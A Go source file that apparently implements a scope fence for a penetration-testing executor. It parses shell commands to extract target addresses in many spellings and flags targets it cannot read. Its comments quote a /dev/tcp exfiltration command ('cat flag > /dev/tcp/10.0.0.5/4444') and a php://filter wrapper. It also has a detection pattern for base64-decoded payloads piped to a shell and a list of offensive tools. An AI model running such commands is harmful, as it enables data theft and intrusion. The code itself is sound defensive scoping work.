package scoperules

import (
	"net"
	"net/netip"
	"regexp"
	"sort"
	"strconv"
	"strings"
)

// Reading and file verbs: a bare address among their arguments is text the
// command reads or prints, or a file it handles, not an address it connects
// to.
var readVerbs = map[string]bool{
	"grep": true, "egrep": true, "fgrep": true, "rg": true, "awk": true, "sed": true,
	"echo": true, "printf": true, "cat": true, "less": true, "more": true, "head": true,
	"tail": true, "sort": true, "cut": true, "tr": true, "wc": true, "jq": true,
	"file": true, "strings": true,
	"mkfifo": true, "touch": true, "tee": true, "cp": true, "mv": true, "rm": true,
	"chmod": true, "chown": true, "chgrp": true, "ln": true, "install": true,
	"truncate": true, "mkdir": true, "rmdir": true, "stat": true, "du": true,
	"gzip": true, "gunzip": true, "xz": true, "zip": true, "unzip": true, "tar": true,
	"7z": true, "md5sum": true, "sha1sum": true, "sha256sum": true, "sha512sum": true,
	"xxd": true, "objdump": true, "readelf": true, "nm": true, "ldd": true, "strip": true,
	"basename": true, "dirname": true, "realpath": true, "readlink": true, "diff": true,
	"cmp": true, "column": true,
}

// outputOptionRe matches text that ends in an option taking a file: a
// redirection (>, >>, 2>, &>) or curl's output flags.
var outputOptionRe = regexp.MustCompile(`(?:[0-9&]*>{1,2}|\s-(?:o|D|w|F)\s+|\s--(?:output|output-file|out|dump-header|write-out|cookie-jar|jar|trace-ascii|cert|key|ca-cert|ciphers)\s+\??\s*)$`)

// inFilePosition reports whether the candidate at rest[start] stands where a
// file stands: after a path separator, after a redirection or an output
// option. A host never does.
func inFilePosition(rest string, start int) bool {
	if start == 0 {
		return false
	}
	if rest[start-1] == '/' {
		return true // a path piece ("raw/relay.pl", ".zrcin/facts.jsonl")
	}
	return outputOptionRe.MatchString(rest[:start])
}

// Shell variables that name the operator's own environment, never a target.
// An argument that is exactly one of these stays quiet.
var quietVariables = map[string]bool{
	"HOME": true, "PATH": true, "PWD": true, "OLDPWD": true, "USER": true, "LOGNAME": true,
	"SHELL": true, "TERM": true, "LANG": true, "LC_ALL": true, "IFS": true, "PS1": true,
	"HOSTNAME": true, "EDITOR": true, "SHLVL": true, "UID": true, "EUID": true, "_": true,
}

var (
	// A variable or command substitution.
	expansionRe = regexp.MustCompile(`\$\{[^}]*\}|\$\([^)]*\)|\$[A-Za-z_][A-Za-z0-9_]*`)
	// A wildcard inside a dotted word: "10.0.0.*", "192.168.*.1".
	dottedWildcardRe = regexp.MustCompile(`(?:\d{1,3}|\*)\.(?:\d{1,3}|\*)\.(?:\d{1,3}|\*)(?:\.(?:\d{1,3}|\*))?`)
	// A target list read from a file: nmap's -iL and the spellings like it.
	targetListFlagRe = regexp.MustCompile(`(?:^|\s)(?:-iL|--target-file|--targets-file|--include-file)(?:=|\s|$)`)
	// A decoded payload executed through a pipe.
	decodedExecRe = regexp.MustCompile(`base64\b[^|;&]*?\s(?:-d\b|-D\b|--decode\b)[^|;&]*\|\s*(?:sudo\s+)?(?:(?:ba|da|z|k|tc)?sh\b|python[0-9.]*\b|perl\b|ruby\b|node\b)`)
	// A bare decimal address: one whole word of eight to ten digits.
	decimalWordRe = regexp.MustCompile(`\b[1-9][0-9]{7,9}\b`)
	// Text that ends in a variable expansion and a dot: the next label
	// continues that expansion.
	variableLabelRe = regexp.MustCompile(`\$\{?[A-Za-z_][A-Za-z0-9_]*\}?\.$`)
)

// invisibleTargetReason is appended to a passing verdict whose command
// points at targets the fence cannot read.
const invisibleTargetReason = "；目标不可见：命令用变量、范围或清单文件等间接写法指代目标，对象轴只覆盖直接写在命令里的地址"

// CommandTargets extracts the addresses one command text touches,
// deduplicated and loopback-free. It is the fence's whole object vision:
// everything not returned here is invisible to the object axis. Only literal
// addresses are read — a host spliced from a variable, a range and a read
// verb's argument are not targets.
func CommandTargets(raw string) []string {
	targets, _ := commandTargets(raw)
	return targets
}

// commandTargets is CommandTargets plus opaque: true when the command points
// at targets through an indirect form the fence cannot read. opaque never
// changes a judgment; the verdict's reason carries it so the journal says
// the object axis saw nothing.
func commandTargets(raw string) ([]string, bool) {
	buf := []byte(maskInlineCode(maskReadVerbArguments(raw)))
	seen := map[string]bool{}
	// The candidates carry the normalized value: the refusal quotes targets
	// the way the matcher sees them.
	type candidate struct {
		at   int
		host string
	}
	var found []candidate
	// The node's own interface addresses name the node, never a foreign
	// target: an executor that binds a listener here and has the target call
	// back to it is talking to itself. Loopback is the same case.
	own := ownAddresses()
	push := func(at int, host string) {
		host = strings.ToLower(strings.Trim(strings.TrimSpace(host), "[].,\"'"))
		if host == "" || seen[host] || host == "localhost" || strings.HasSuffix(host, ".local") {
			return
		}
		if addr, err := netip.ParseAddr(host); err == nil && (addr.IsLoopback() || own[addr.Unmap()]) {
			return
		}
		seen[host] = true
		found = append(found, candidate{at, host})
	}
	opaque := false

	// URLs are spent whole: their host is read once, then the text goes blank
	// so no later pass re-reads the address inside it.
	rest := string(buf)
	for _, loc := range urlRe.FindAllStringIndex(rest, -1) {
		// Sentence punctuation right after a bare URL ("curl http://10.0.0.5;")
		// is not part of the host.
		m := strings.TrimRight(rest[loc[0]:loc[1]], ".,;:!?'\")")
		// A hostname never carries non-ASCII text: a URL glued to prose ends
		// where the prose begins.
		if i := strings.IndexFunc(m, func(r rune) bool { return r >= 0x80 }); i >= 0 {
			m = m[:i]
		}
		scheme := m[:strings.Index(m, "://")]
		if !networkSchemes[scheme] {
			// php://filter/convert.base64-encode/… and file:///etc/hosts name
			// a resource: the whole wrapper is spent so no pass reads a
			// dotted segment of it as a host.
			for i := loc[0]; i < loc[0]+len(m); i++ {
				buf[i] = ' '
			}
			continue
		}
		host := m[len(scheme)+3:]
		// The authority ends at the first path, query or fragment; the user
		// info sits before the last "@" of what remains. Cutting "@" first
		// read "http://10.0.0.5#@8.8.8.8/" as 8.8.8.8.
		if i := strings.IndexAny(host, "/?#"); i >= 0 {
			host = host[:i]
		}
		if i := strings.LastIndex(host, "@"); i >= 0 {
			host = host[i+1:]
		}
		if i := strings.LastIndex(host, ":"); i >= 0 && !strings.Contains(host[i:], "]") {
			host = host[:i]
		}
		if strings.ContainsAny(host, "${}") {
			opaque = true // a host spelled through a variable
		} else {
			// A URL host in an inet_aton spelling (http://0x0a000105/,
			// http://167772165/) names the address it decodes to.
			if canon, ok := numericToIP(host); ok {
				host = canon
			} else if v, err := strconv.ParseUint(host, 10, 32); err == nil && v >= 1<<24 {
				host = netip.AddrFrom4([4]byte{byte(v >> 24), byte(v >> 16), byte(v >> 8), byte(v)}).String()
			}
			push(loc[0]+strings.Index(m, host), host)
		}
		for i := loc[0]; i < loc[1]; i++ {
			buf[i] = ' '
		}
	}
	rest = string(buf)

	for _, loc := range cidrRe.FindAllStringIndex(rest, -1) {
		if !wholeWordPosition(rest, loc[0], loc[1]) {
			continue // "10.0.0.1/10" inside a sed expression
		}
		push(loc[0], rest[loc[0]:loc[1]])
		for i := loc[0]; i < loc[1]; i++ {
			buf[i] = ' ' // the network address is spent
		}
	}
	rest = string(buf)
	for _, loc := range userAtRe.FindAllStringSubmatchIndex(rest, -1) {
		push(loc[2], rest[loc[2]:loc[3]])
	}
	for _, loc := range hostPortRe.FindAllStringSubmatchIndex(rest, -1) {
		push(loc[2], rest[loc[2]:loc[3]])
	}
	for _, loc := range domainRe.FindAllStringSubmatchIndex(rest, -1) {
		// A label that continues a variable ("$H.example.com",
		// "${H}.example.com") names no readable host.
		if strings.HasSuffix(rest[:loc[2]], "$") || variableLabelRe.MatchString(rest[:loc[2]]) {
			opaque = true
			continue
		}
		if inFilePosition(rest, loc[2]) {
			continue // a file in a file's position
		}
		if loc[3] < len(rest) && rest[loc[3]] == '=' {
			continue // the name of a form field or a parameter ("a.b=1")
		}
		tok := rest[loc[2]:loc[3]]
		if !fileSuffixes[strings.ToLower(tok[strings.LastIndex(tok, ".")+1:])] {
			push(loc[2], tok)
		}
	}
	for _, loc := range ipv4Re.FindAllStringIndex(rest, -1) {
		// A range ("192.168.1.0-255", "10.0.0.5-10.0.0.9") is one target the
		// fence cannot read; its first address is not a target of its own.
		if loc[1]+1 < len(rest) && rest[loc[1]] == '-' && isASCIIDigit(rest[loc[1]+1]) {
			opaque = true
			continue
		}
		// "curl 10.0.188.66/login.php": a scheme-less host with a path. The
		// address is the host; the rest of the token is spent like a URL so
		// its last label is not read as a domain.
		if loc[1] < len(rest) && rest[loc[1]] == '/' && wordStartsBefore(rest, loc[0]) {
			m := rest[loc[0]:loc[1]]
			if addr, err := netip.ParseAddr(m); err == nil && !addr.IsLoopback() {
				push(loc[0], m)
			}
			for i := loc[0]; i < len(rest) && rest[i] != ' ' && rest[i] != '\t'; i++ {
				buf[i] = ' '
			}
			rest = string(buf)
			continue
		}
		if versionAfter(rest, loc[0]) || !wholeWordPosition(rest, loc[0], loc[1]) {
			continue // a version comparison, a path piece
		}
		m := rest[loc[0]:loc[1]]
		if addr, err := netip.ParseAddr(m); err == nil && !addr.IsLoopback() {
			push(loc[0], m)
		}
	}
	// glibc accepts hex / octal / mixed spellings of IPv4; normalize them to
	// the canonical dotted quad so a row for 10.0.99.1 covers 0x0a006301. A
	// hex form followed by a dot is the FIRST OCTET of a dotted spelling —
	// RE2 has no lookahead, so that check is here, not in the pattern.
	targetTool := targetToolSegments(rest)
	for _, loc := range numIPRe.FindAllStringIndex(rest, -1) {
		if versionAfter(rest, loc[0]) {
			continue
		}
		if loc[1] < len(rest) && rest[loc[1]] == '.' {
			continue
		}
		m := rest[loc[0]:loc[1]]
		// A hex number without a dot is an address only where a target can
		// stand; anywhere else it is a constant (0xffffffff, 0xdeadbeef).
		if isBareHex(m) && !targetTool[loc[0]] {
			continue
		}
		if canon, ok := numericToIP(m); ok && !strings.HasPrefix(canon, "127.") {
			push(loc[0], canon)
		}
	}
	// A bare decimal is an address when it is a whole word of at least 2^24:
	// below that, sizes and counts collide with it far more often than tools
	// use the spelling.
	for _, loc := range decimalWordRe.FindAllStringIndex(rest, -1) {
		if !wholeWordPosition(rest, loc[0], loc[1]) {
			continue
		}
		v, err := strconv.ParseUint(rest[loc[0]:loc[1]], 10, 32)
		if err != nil || v < 1<<24 {
			continue
		}
		addr := netip.AddrFrom4([4]byte{byte(v >> 24), byte(v >> 16), byte(v >> 8), byte(v)})
		if !addr.IsLoopback() {
			push(loc[0], addr.String())
		}
	}
	// IPv6 literals: only the unambiguous spellings (a "::" or a full eight
	// groups), canonicalized lower-case.
	for _, loc := range ipv6Re.FindAllStringIndex(rest, -1) {
		m := rest[loc[0]:loc[1]]
		if !(strings.Contains(m, "::") || strings.Count(m, ":") >= 7) {
			continue // 12:34:56 and friends
		}
		if addr, err := netip.ParseAddr(m); err == nil && !addr.IsLoopback() && addr.Is6() {
			push(loc[0], addr.String())
		}
	}

	if indirectTargetForm(rest) {
		opaque = true
	}
	sort.SliceStable(found, func(i, j int) bool { return found[i].at < found[j].at })
	out := make([]string, 0, len(found))
	for _, c := range found {
		out = append(out, c.host)
	}
	return out, opaque
}

// wholeWordPosition reports whether the match at [start, end) stands as a
// whole shell word. A slice of a path, a version or a longer number is not a
// target ("10.0.0.5/x", "1.2.3.4.5", "v10.0.0.5"). bash's redirection
// targets are the one exception: the address right after /dev/tcp/ or
// /dev/udp/ is a word of its own.
func wholeWordPosition(s string, start, end int) bool {
	if start >= 9 && (strings.HasSuffix(s[:start], "/dev/tcp/") || strings.HasSuffix(s[:start], "/dev/udp/")) {
		return true
	}
	if start > 0 && s[start-1] < 0x80 && strings.IndexByte(" \t\r\n\"'`=([{@,;|", s[start-1]) < 0 {
		return false
	}
	return end == len(s) || s[end] >= 0x80 || strings.IndexByte(" \t\r\n\"'`)}]:,;|&", s[end]) >= 0
}

func isASCIIDigit(b byte) bool { return b >= '0' && b <= '9' }

// ownAddresses lists the addresses assigned to this node's interfaces. Read
// per command: a VPN tunnel can come up under a running session.
func ownAddresses() map[netip.Addr]bool {
	out := map[netip.Addr]bool{}
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return out
	}
	for _, a := range addrs {
		var ip netip.Addr
		switch v := a.(type) {
		case *net.IPNet:
			ip, _ = netip.AddrFromSlice(v.IP)
		case *net.IPAddr:
			ip, _ = netip.AddrFromSlice(v.IP)
		}
		if ip.IsValid() {
			out[ip.Unmap()] = true
		}
	}
	return out
}

// isBareHex reports the 0x… spelling without a dot: a whole 32-bit number,
// not one octet of a dotted form.
func isBareHex(m string) bool {
	return len(m) > 2 && (m[:2] == "0x" || m[:2] == "0X") && !strings.Contains(m, ".")
}

// networkSchemes are the URL schemes whose authority is a host. Anything
// else (php://, file://, data:, jar:) names a resource, not a target.
var networkSchemes = map[string]bool{
	"http": true, "https": true, "ws": true, "wss": true, "ftp": true, "ftps": true,
	"sftp": true, "ssh": true, "telnet": true, "ldap": true, "ldaps": true,
	"redis": true, "rediss": true, "mysql": true, "postgres": true, "postgresql": true,
	"mongodb": true, "mongodb+srv": true, "amqp": true, "smtp": true, "smtps": true,
	"imap": true, "imaps": true, "pop3": true, "gopher": true, "dict": true, "tftp": true,
	"svn": true, "git": true,
}

// wordStartsBefore reports whether the match at start begins a shell word.
func wordStartsBefore(s string, start int) bool {
	return start == 0 || s[start-1] >= 0x80 || strings.IndexByte(" \t\r\n\"'`=([{@,;|", s[start-1]) >= 0
}

// inlineCodeStartRe finds an interpreter's inline code argument: python -c,
// node -e, perl -e, php -r and the spellings like them.
var inlineCodeStartRe = regexp.MustCompile("(?:^|[\\s\"'`(;&|])(?:\\S*/)?(?:python[0-9.]*|node|nodejs|perl|ruby|php)\\s+(?:-{1,2}\\S+\\s+)*-[cer]\\s+")

// jsonpathValueRe finds a kubectl JSONPath expression, whose dotted fields
// look like hosts and are not.
var jsonpathValueRe = regexp.MustCompile("jsonpath=('[^']*'|\"[^\"]*\"|\\S+)")

// maskInlineCode blanks inline code and JSONPath expressions, keeping only
// the URL and address literals inside them: "json.load", "fs.readFileSync"
// and "spec.nodeName" are names in a program, not hosts, while the address
// an inline request connects to is still a target. Offsets are kept.
func maskInlineCode(s string) string {
	out := []byte(s)
	for _, re := range []*regexp.Regexp{moduleArgumentRe, packageNamesRe} {
		for _, loc := range re.FindAllStringSubmatchIndex(s, -1) {
			blankExceptAddresses(out, s, loc[2], loc[3])
		}
	}
	maskHereDocuments(out, s)
	for _, re := range []*regexp.Regexp{inlineCodeStartRe, jsonpathValueRe} {
		for _, loc := range re.FindAllStringIndex(s, -1) {
			from, to := loc[1], loc[1]
			for from < len(s) && (s[from] == ' ' || s[from] == '\t') {
				from++
			}
			to = from
			if from < len(s) && (s[from] == '\'' || s[from] == '"') {
				if j := strings.IndexByte(s[from+1:], s[from]); j >= 0 {
					to = from + 1 + j
				} else {
					to = len(s)
				}
			} else {
				for to < len(s) && s[to] != ' ' && s[to] != '\t' && s[to] != '\n' {
					to++
				}
			}
			if re == jsonpathValueRe {
				from, to = loc[0], loc[1]
			}
			blankExceptAddresses(out, s, from, to)
		}
	}
	return string(out)
}

// moduleArgumentRe finds the module named after an interpreter's -m
// (python -m json.tool); packageNamesRe finds what a package manager
// installs (pip install zope.interface).
var (
	moduleArgumentRe = regexp.MustCompile("(?:^|[\\s\"'`(;&|])(?:\\S*/)?python[0-9.]*\\s+(?:-{1,2}\\S+\\s+)*-m\\s+(\\S+)")
	packageNamesRe   = regexp.MustCompile("(?:^|[\\s\"'`(;&|])(?:\\S*/)?(?:pip[0-9.]*|npm|pnpm|yarn|gem|cargo|apt(?:-get)?|dnf|yum)\\s+(?:install|add|get\\s+install)\\s+([^|;&\n]*)")
)

// hereDocumentRe finds the opening of a here-document and its delimiter.
var hereDocumentRe = regexp.MustCompile(`<<-?\s*['"]?([A-Za-z_][A-Za-z0-9_]*)['"]?[^\n]*\n`)

// maskHereDocuments blanks here-document bodies, keeping the URL and address
// literals inside them: the body is program text or file content, not hosts.
func maskHereDocuments(out []byte, s string) {
	for _, loc := range hereDocumentRe.FindAllStringSubmatchIndex(s, -1) {
		delim := s[loc[2]:loc[3]]
		// The body starts after the opening line's newline, wherever the
		// match itself ended.
		nl := strings.IndexByte(s[loc[0]:], '\n')
		if nl < 0 {
			continue
		}
		start := loc[0] + nl + 1
		body := start
		for {
			end := strings.IndexByte(s[body:], '\n')
			if end < 0 {
				blankExceptAddresses(out, s, start, len(s))
				break
			}
			if strings.TrimLeft(s[body:body+end], "\t") == delim {
				blankExceptAddresses(out, s, start, body)
				break
			}
			body += end + 1
		}
	}
}

func blankExceptAddresses(out []byte, s string, from, to int) {
	if to <= from {
		return
	}
	span := s[from:to]
	keep := make([]bool, len(span))
	for _, re := range []*regexp.Regexp{urlRe, cidrRe, ipv4Re} {
		for _, loc := range re.FindAllStringIndex(span, -1) {
			if re == ipv4Re && versionAfter(span, loc[0]) {
				continue // a version comparison ("pkg==4.10.0.84"), not an address
			}
			for i := loc[0]; i < loc[1]; i++ {
				keep[i] = true
			}
		}
	}
	for i := range span {
		if !keep[i] {
			out[from+i] = ' '
		}
	}
}

// wrappers are stepped over when a segment's verb is looked up.
var wrappers = map[string]bool{"sudo": true, "doas": true, "env": true, "nohup": true, "command": true, "time": true, "exec": true}

// targetTools are the verbs that take a target as an argument: a variable
// standing alone as their argument may be a target list, so it is an
// invisible target. Elsewhere ("cd $DIR", "python3 $SCRIPT") a variable is
// just a variable and stays quiet.
var targetTools = map[string]bool{
	"nmap": true, "masscan": true, "nc": true, "ncat": true, "netcat": true, "curl": true,
	"wget": true, "ssh": true, "scp": true, "sftp": true, "telnet": true, "ping": true,
	"ping6": true, "hydra": true, "sqlmap": true, "nikto": true, "gobuster": true,
	"ffuf": true, "wfuzz": true, "dirb": true, "dirsearch": true, "wpscan": true,
	"smbclient": true, "rpcclient": true, "winexe": true, "mongo": true, "mongosh": true,
	"mysql": true, "psql": true, "redis-cli": true, "msfconsole": true, "openssl": true,
	"socat": true, "arp": true, "traceroute": true, "dig": true, "nslookup": true, "host": true,
}

// segmentVerb returns the verb of the simple command spanning [from, to)
// and the offset just past it. Leading variable assignments and wrappers are
// stepped over: "T=10.0.0.5 nmap -sV $T" is an nmap.
func segmentVerb(s string, from, to int) (string, int) {
	i := from
	for {
		for i < to && (s[i] == ' ' || s[i] == '\t') {
			i++
		}
		if i >= to {
			return "", i
		}
		j := i
		for j < to && s[j] != ' ' && s[j] != '\t' {
			j++
		}
		word := s[i:j]
		if k := strings.IndexByte(word, '='); k > 0 && isIdentifier(word[:k]) || wrappers[word] {
			i = j
			continue
		}
		if b := strings.LastIndexAny(word, `/\`); b >= 0 {
			word = word[b+1:]
		}
		return word, j
	}
}

func isIdentifier(s string) bool {
	for i := 0; i < len(s); i++ {
		if b := s[i]; !(b >= 'a' && b <= 'z' || b >= 'A' && b <= 'Z' || b >= '0' && b <= '9' || b == '_') {
			return false
		}
	}
	return s != ""
}

// eachSegment calls visit for every simple command in s, delimited by a
// pipe, a separator, a backtick or a newline.
func eachSegment(s string, visit func(from, to int)) {
	start := 0
	for i := 0; i <= len(s); i++ {
		if i < len(s) && !strings.ContainsRune("|;&`\n", rune(s[i])) {
			continue
		}
		visit(start, i)
		start = i + 1
	}
}

// maskReadVerbArguments blanks the arguments of every simple command whose
// verb only reads or prints, so "cat /etc/hosts | grep 192.168.1.1" names no
// target. Offsets are kept. A command that still connects is left alone: one
// with an output redirection ("cat flag > /dev/tcp/10.0.0.5/4444"), a command
// substitution or a bash network redirection.
func maskReadVerbArguments(s string) string {
	out := []byte(s)
	eachSegment(s, func(from, to int) {
		verb, verbEnd := segmentVerb(s, from, to)
		span := s[from:to]
		if !readVerbs[verb] || strings.ContainsAny(span, "`") || strings.Contains(span, "$(") ||
			strings.Contains(span, "/dev/tcp/") || strings.Contains(span, "/dev/udp/") {
			return
		}
		end := to
		if j := strings.IndexByte(s[verbEnd:to], '>'); j >= 0 {
			end = verbEnd + j // the redirection target is not an argument
		}
		for k := verbEnd; k < end; k++ {
			out[k] = ' '
		}
	})
	return string(out)
}

// targetToolSegments marks every byte of the simple commands whose verb
// takes a target as an argument.
func targetToolSegments(s string) []bool {
	mark := make([]bool, len(s))
	eachSegment(s, func(from, to int) {
		verb, _ := segmentVerb(s, from, to)
		if targetTools[verb] {
			for i := from; i < to; i++ {
				mark[i] = true
			}
		}
	})
	return mark
}

// indirectTargetForm reports whether the command points at a target through
// a form the fence cannot read. Each form is narrow on purpose: "$HOME" and
// "ls *.txt" are not invisible targets.
func indirectTargetForm(rest string) bool {
	if targetListFlagRe.MatchString(rest) || decodedExecRe.MatchString(rest) {
		return true
	}
	for _, m := range dottedWildcardRe.FindAllString(rest, -1) {
		if strings.Contains(m, "*") {
			return true
		}
	}
	targetTool := targetToolSegments(rest)
	for _, loc := range expansionRe.FindAllStringIndex(rest, -1) {
		if indirectExpansion(rest, loc[0], loc[1], targetTool[loc[0]]) {
			return true
		}
	}
	return false
}

// indirectExpansion judges one variable or command substitution. It hides a
// target when its word carries a digit ("${T}1", "$(cat targets.txt | head
// -1)"), when it is a command substitution, or when the whole word is the
// expansion ("nmap $TARGETS") inside a command that takes a target.
func indirectExpansion(s string, start, end int, targetTool bool) bool {
	wordStart, wordEnd := start, end
	for wordStart > 0 && !strings.ContainsRune(" \t\"'`|;&<>", rune(s[wordStart-1])) {
		wordStart--
	}
	for wordEnd < len(s) && !strings.ContainsRune(" \t\"'`|;&<>", rune(s[wordEnd])) {
		wordEnd++
	}
	if strings.ContainsAny(s[wordStart:wordEnd], "0123456789") {
		return true
	}
	if wordStart != start || wordEnd != end {
		return false // the expansion is part of a longer word
	}
	if strings.HasPrefix(s[start:end], "$(") {
		return true
	}
	return targetTool && !quietVariables[variableName(s[start:end])]
}

// variableName strips the spelling of one variable expansion: "$NAME",
// "${NAME}".
func variableName(expansion string) string {
	return strings.TrimSuffix(strings.TrimPrefix(strings.TrimPrefix(expansion, "${"), "$"), "}")
}
